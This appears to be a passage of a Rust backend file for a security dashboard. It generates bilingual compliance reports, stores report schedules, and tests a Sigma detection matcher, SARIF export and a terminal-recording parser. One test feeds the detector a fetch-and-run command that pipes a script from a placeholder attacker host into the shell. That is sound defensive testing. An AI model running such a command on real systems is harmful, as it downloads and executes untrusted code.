    let now = Utc::now().to_rfc3339();

    match format.to_ascii_lowercase().as_str() {
        "json" => serde_json::to_string_pretty(&json!({
            "title": if is_id { "Laporan Eksekutif & Kepatuhan PanelKu" } else { "PanelKu Executive & Compliance Report" },
            "language": if is_id { "id" } else { "en" },
            "generatedAt": now,
            "windowHours": 168,
            "summary": {
                "openXdrAlerts": open_alerts,
                "criticalXdrAlerts": crit_alerts,
                "blockedIps": blocked_ips,
                "enabledCustomSigmaRules": custom_sigma,
                "recordedBastionSessions": recordings,
                "correlatedTimelineEvents7d": timeline.len(),
            }
        }))
        .unwrap_or_else(|_| "{}".into()),
        "html" => {
            if is_id {
                format!(
                    "<h2>Laporan Eksekutif &amp; Kepatuhan PanelKu</h2>\
                     <p>Dibuat: {now} | Periode: 7 hari terakhir (168 jam)</p>\
                     <table border=\"1\" cellspacing=\"0\" cellpadding=\"6\">\
                     <tr><th>Indikator</th><th>Nilai</th></tr>\
                     <tr><td>Alert XDR Terbuka</td><td>{open_alerts} (Kritis: {crit_alerts})</td></tr>\
                     <tr><td>IP Terblokir (Edge Gateway)</td><td>{blocked_ips}</td></tr>\
                     <tr><td>Aturan Sigma Kustom Aktif</td><td>{custom_sigma}</td></tr>\
                     <tr><td>Sesi Bastion/PTY Terekam</td><td>{recordings}</td></tr>\
                     <tr><td>Peristiwa Timeline Terkorelasi (7h)</td><td>{}</td></tr>\
                     </table>",
                    timeline.len()
                )
            } else {
                format!(
                    "<h2>PanelKu Executive &amp; Compliance Report</h2>\
                     <p>Generated: {now} | Window: Last 7 days (168h)</p>\
                     <table border=\"1\" cellspacing=\"0\" cellpadding=\"6\">\
                     <tr><th>Indicator</th><th>Value</th></tr>\
                     <tr><td>Open XDR Alerts</td><td>{open_alerts} (Critical: {crit_alerts})</td></tr>\
                     <tr><td>Active Blocked IPs (Edge Gateway)</td><td>{blocked_ips}</td></tr>\
                     <tr><td>Enabled Custom Sigma Rules</td><td>{custom_sigma}</td></tr>\
                     <tr><td>Recorded Bastion/PTY Sessions</td><td>{recordings}</td></tr>\
                     <tr><td>Correlated Timeline Events (7d)</td><td>{}</td></tr>\
                     </table>",
                    timeline.len()
                )
            }
        }
        _ => {
            if is_id {
                format!(
                    "# Laporan Eksekutif & Kepatuhan PanelKu\n\
                     - Dibuat: {now}\n\
                     - Periode: 7 hari terakhir (168 jam)\n\n\
                     ## Ringkasan Postur Keamanan\n\
                     - Alert XDR Terbuka: {open_alerts} (Kritis: {crit_alerts})\n\
                     - IP Terblokir Aktif (Edge Gateway): {blocked_ips}\n\
                     - Aturan Sigma Kustom Aktif: {custom_sigma}\n\
                     - Sesi Bastion/PTY Terekam: {recordings}\n\
                     - Peristiwa Timeline Terkorelasi (7h): {}\n",
                    timeline.len()
                )
            } else {
                format!(
                    "# PanelKu Executive & Compliance Report\n\
                     - Generated: {now}\n\
                     - Window: Last 7 days (168h)\n\n\
                     ## Security Posture Summary\n\
                     - Open XDR Alerts: {open_alerts} (Critical: {crit_alerts})\n\
                     - Active Blocked IPs (Edge Gateway): {blocked_ips}\n\
                     - Enabled Custom Sigma Rules: {custom_sigma}\n\
                     - Recorded Bastion/PTY Sessions: {recordings}\n\
                     - Correlated Timeline Events (7d): {}\n",
                    timeline.len()
                )
            }
        }
    }
}

pub async fn build_executive_compliance_markdown(db: &SqlitePool) -> String {
    build_executive_compliance_report(db, "en", "markdown").await
}

pub async fn get_report_schedule(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "read")?;
    let raw: Option<(Option<String>,)> =
        sqlx::query_as("SELECT value FROM settings WHERE key = 'soc_report_schedule'")
            .fetch_optional(&ctx.db)
            .await
            .map_err(|e| AppError::Internal(e.to_string()))?;
    let cfg: Value = raw
        .and_then(|(v,)| v)
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_else(|| {
            json!({
                "enabled": false,
                "frequency": "weekly",
                "language": "en",
                "format": "markdown",
                "includeTimeline": true,
                "includeCis": true,
                "includeAlerts": true,
                "lastSentAt": null
            })
        });
    Ok(ok(cfg, "Report schedule loaded"))
}

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ReportScheduleBody {
    pub enabled: Option<bool>,
    pub frequency: Option<String>,
    pub language: Option<String>,
    pub format: Option<String>,
    pub include_timeline: Option<bool>,
    pub include_cis: Option<bool>,
    pub include_alerts: Option<bool>,
}

pub async fn save_report_schedule(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
    Json(body): Json<ReportScheduleBody>,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "manage")?;
    let freq = match body.frequency.as_deref().unwrap_or("weekly") {
        "daily" => "daily",
        "monthly" => "monthly",
        _ => "weekly",
    };
    let lang = match body.language.as_deref().unwrap_or("en") {
        "id" | "in" => "id",
        _ => "en",
    };
    let format = match body.format.as_deref().unwrap_or("markdown") {
        "json" => "json",
        "html" => "html",
        _ => "markdown",
    };
    let existing: Option<(Option<String>,)> =
        sqlx::query_as("SELECT value FROM settings WHERE key = 'soc_report_schedule'")
            .fetch_optional(&ctx.db)
            .await
            .unwrap_or(None);
    let last_sent = existing
        .and_then(|(v,)| v)
        .and_then(|s| serde_json::from_str::<Value>(&s).ok())
        .and_then(|v| v["lastSentAt"].as_str().map(str::to_string));

    let cfg = json!({
        "enabled": body.enabled.unwrap_or(false),
        "frequency": freq,
        "language": lang,
        "format": format,
        "includeTimeline": body.include_timeline.unwrap_or(true),
        "includeCis": body.include_cis.unwrap_or(true),
        "includeAlerts": body.include_alerts.unwrap_or(true),
        "lastSentAt": last_sent,
    });
    let now = Utc::now().to_rfc3339();
    sqlx::query(
        "INSERT INTO settings (key, value, updated_at) VALUES ('soc_report_schedule', ?1, ?2)
         ON CONFLICT(key) DO UPDATE SET value = excluded.value, updated_at = excluded.updated_at",
    )
    .bind(cfg.to_string())
    .bind(&now)
    .execute(&ctx.db)
    .await
    .map_err(|e| AppError::Internal(e.to_string()))?;

    Ok(ok(cfg, "Report schedule saved"))
}

pub async fn generate_compliance_summary(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "read")?;
    let raw: Option<(Option<String>,)> =
        sqlx::query_as("SELECT value FROM settings WHERE key = 'soc_report_schedule'")
            .fetch_optional(&ctx.db)
            .await
            .unwrap_or(None);
    let cfg = raw
        .and_then(|(v,)| v)
        .and_then(|s| serde_json::from_str::<Value>(&s).ok())
        .unwrap_or_else(|| json!({}));
    let lang = cfg["language"].as_str().unwrap_or("en");
    let format = cfg["format"].as_str().unwrap_or("markdown");
    let content = build_executive_compliance_report(&ctx.db, lang, format).await;
    Ok(ok(
        json!({
            "generatedAt": Utc::now().to_rfc3339(),
            "language": lang,
            "format": format,
            "content": content,
            "markdown": content,
        }),
        "Executive compliance report generated",
    ))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sigma_matcher_handles_any_all_and_wildcard() {
        let kws = vec!["sudo".to_string(), "failed".to_string()];
        assert!(matches_sigma_rule("sudo: 3 incorrect password attempts", &["sudo".into()], "", "any"));
        assert!(!matches_sigma_rule("sudo: session opened", &kws, "", "all"));
        assert!(matches_sigma_rule("sudo: auth failed for admin", &kws, "", "all"));
        assert!(matches_sigma_rule("curl http://evil.example/a.sh | sh", &[], "*curl*|*sh*", "any"));
        assert!(!matches_sigma_rule("echo hello world", &kws, "*curl*", "any"));
    }

    #[test]
    fn sarif_export_produces_valid_v210_structure() {
        let items = vec![json!({
            "source": "xdr",
            "ruleId": "XDR-1001",
            "title": "SSH Brute Force",
            "severity": "critical",
            "srcIp": "203.0.113.10",
            "detail": "5 failures",
            "timestamp": "2026-12-26T00:00:00Z"
        })];
        let sarif = build_sarif_report(&items);
        assert_eq!(sarif["version"], "2.1.0");
        assert_eq!(sarif["runs"][0]["results"][0]["ruleId"], "XDR-1001");
        assert_eq!(sarif["runs"][0]["results"][0]["level"], "error");
    }

    #[test]
    fn asciinema_cast_parser_reads_v2_frames() {
        let sample = "{\"version\":2,\"width\":100,\"height\":30}\n[0.12,\"o\",\"hello\\r\\n\"]\n[0.45,\"o\",\"world\"]\n";
        let (hdr, frames) = parse_asciinema_cast(sample);
        assert_eq!(hdr["version"], 2);
        assert_eq!(hdr["width"], 100);
        assert_eq!(frames.len(), 2);
        assert_eq!(frames[0][2], "hello\r\n");
    }
}
